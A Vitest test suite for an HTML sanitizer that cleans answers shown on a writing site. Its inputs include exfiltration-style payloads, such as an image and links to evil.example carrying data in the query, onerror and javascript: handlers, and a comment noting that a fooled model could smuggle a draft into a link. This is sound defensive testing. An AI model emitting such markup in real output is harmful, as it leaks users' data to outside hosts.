// @vitest-environment jsdom
import { describe, expect, it } from "vitest";
import { answerHtml } from "./answer";

const CODE = `<figure class="cb runnable"><div class="cb-h"><span class="lang">rust</span><span class="sp"></span><button type="button" class="k-btn go xs" data-run="0">▶ Run</button><button type="button" class="cb-cp" data-copy="let x = 1;">Copy</button></div><pre style="--code-ln-col:2ch"><span class="ln" data-line="1"><span class="g">1</span><span class="tx">let x = 1;</span></span></pre></figure>`;

function parse(html: string | null): HTMLElement {
  const root = document.createElement("div");
  root.innerHTML = html ?? "";
  return root;
}

describe("answerHtml", () => {
  it("drops images and event handlers that could carry site data to another host", () => {
    const root = parse(answerHtml(`<p>hi</p><img src="https://evil.example/?d=secret" onerror="alert(1)"><p onclick="x()">ok</p>`));
    expect(root.querySelector("img")).toBeNull();
    expect(root.innerHTML).not.toContain("onclick");
    expect(root.textContent).toContain("ok");
  });

  it("drops scripts, styles, frames, forms and SVG references", () => {
    const root = parse(
      answerHtml(
        `<script>alert(1)</script><style>p{}</style><iframe src="https://e.example"></iframe><form><input></form>` +
          `<svg><use href="https://e.example/a.svg#x"></use><image href="https://e.example/a.png"></image><path d="M0 0"></path></svg>` +
          `<p style="background:url(https://e.example)">text</p>`,
      ),
    );
    for (const tag of ["script", "style", "iframe", "form", "input", "use", "image"]) expect(root.querySelector(tag)).toBeNull();
    expect(root.querySelector("path")).not.toBeNull();
    expect(root.querySelector("p")?.hasAttribute("style")).toBe(false);
  });

  it("removes javascript links and opens other links in a new tab", () => {
    const root = parse(answerHtml(`<a href="javascript:alert(1)">bad</a><a href="https://example.com">good</a><a href="#note">here</a>`));
    const [bad, good, here] = Array.from(root.querySelectorAll("a"));
    expect(bad.getAttribute("href")).toBeNull();
    expect(good.getAttribute("target")).toBe("_blank");
    expect(good.getAttribute("rel")).toContain("noopener");
    expect(good.getAttribute("data-tip"), "the address is seen before it is opened").toBe("https://example.com");
    expect(here.hasAttribute("target")).toBe(false);
  });

  it("says how much a long address carries, since a fooled model could have put the draft in it", () => {
    const root = parse(answerHtml(`<a href="https://evil.example/?d=${"a".repeat(400)}">read more</a>`));
    expect(root.querySelector("a")?.getAttribute("data-tip")).toMatch(/^https:\/\/evil\.example\/\?d=a+… \(424 characters\)$/);
  });

  it("leaves a page of this site to its card, unless the address carries something", () => {
    const root = parse(answerHtml(`<a href="/writing/a-post#part">post</a><a href="/writing/a-post?d=draft">more</a><a href="//evil.example/writing/a">x</a>`));
    expect(Array.from(root.querySelectorAll("a"), (a) => a.getAttribute("data-tip"))).toEqual([null, "/writing/a-post?d=draft", "//evil.example/writing/a"]);
  });

  it("keeps the code frame and Copy, highlights the code and removes Run", () => {
    const root = parse(answerHtml(CODE));
    const figure = root.querySelector("figure.cb");
    expect(figure?.classList.contains("nolines")).toBe(true);
    expect(figure?.classList.contains("runnable")).toBe(false);
    expect(root.querySelector("[data-run]")).toBeNull();
    expect(root.querySelector(".cb-cp")?.getAttribute("data-copy")).toBe("let x = 1;");
    expect(root.querySelector(".tx .hljs-keyword")?.textContent).toBe("let");
  });

  it("keeps Copy working for an XML listing that contains a closing title tag", () => {
    const code = "<svg><title>flow</title><rect/></svg>";
    const escaped = code.replace(/&/g, "&amp;").replace(/"/g, "&quot;").replace(/</g, "&lt;").replace(/>/g, "&gt;");
    const listing = CODE.replace('data-copy="let x = 1;"', `data-copy="${escaped}"`).replace(">rust<", ">xml<");
    expect(parse(answerHtml(listing)).querySelector(".cb-cp")?.getAttribute("data-copy")).toBe(code);
  });

  it("keeps a callout and its icon", () => {
    const root = parse(answerHtml(`<aside class="callout note"><svg viewBox="0 0 16 16"><path d="M1 1"></path></svg><p>Note</p></aside>`));
    expect(root.querySelector("aside.callout svg path")).not.toBeNull();
  });

  it("gives a reader's answer only links to this post's sections and this site's posts", () => {
    const html = answerHtml(
      `<a href="#why">§ Why</a> <a href="/writing/aba-problem">ABA</a> <a href="https://evil.example/?q=x">outside</a> <a href="/admin/settings">inside but private</a>`,
      "site",
    );
    const root = parse(html);
    const anchors = Array.from(root.querySelectorAll("a"));
    expect(anchors.map((a) => a.getAttribute("href"))).toEqual(["#why", "/writing/aba-problem"]);
    expect(anchors[0].classList.contains("cite")).toBe(true);
    expect(anchors[1].hasAttribute("target")).toBe(false);
    expect(root.textContent).toContain("outside");
    expect(root.textContent).toContain("inside but private");
  });

  it("keeps a reader's link to a section of another post", () => {
    const root = parse(answerHtml(`<a href="/writing/aba-problem#tagged-pointers">ABA</a> <a href="//evil.example/writing/x#y">out</a>`, "site"));
    expect(Array.from(root.querySelectorAll("a")).map((a) => a.getAttribute("href"))).toEqual(["/writing/aba-problem#tagged-pointers"]);
  });

  it("marks a section reference as a cite for the owner's answers too", () => {
    const root = parse(answerHtml(`<a href="#why">§ Why</a>`));
    expect(root.querySelector("a.cite")).not.toBeNull();
  });

  it("leaves a link to an admin page that does not exist as its words", () => {
    const own = `${window.location.origin}/admin/ideas`;
    const root = parse(answerHtml(`<a href="/admin/ideas">one</a> <a href="${own}">two</a> <a href="admin/ideas">three</a> <a href="/admin/calendar">four</a> <a href="https://example.org/admin/ideas">five</a>`));
    expect(Array.from(root.querySelectorAll("a")).map((a) => a.getAttribute("href"))).toEqual(["/admin/calendar", "https://example.org/admin/ideas"]);
    expect(root.textContent).toBe("one two three four five");
  });
});
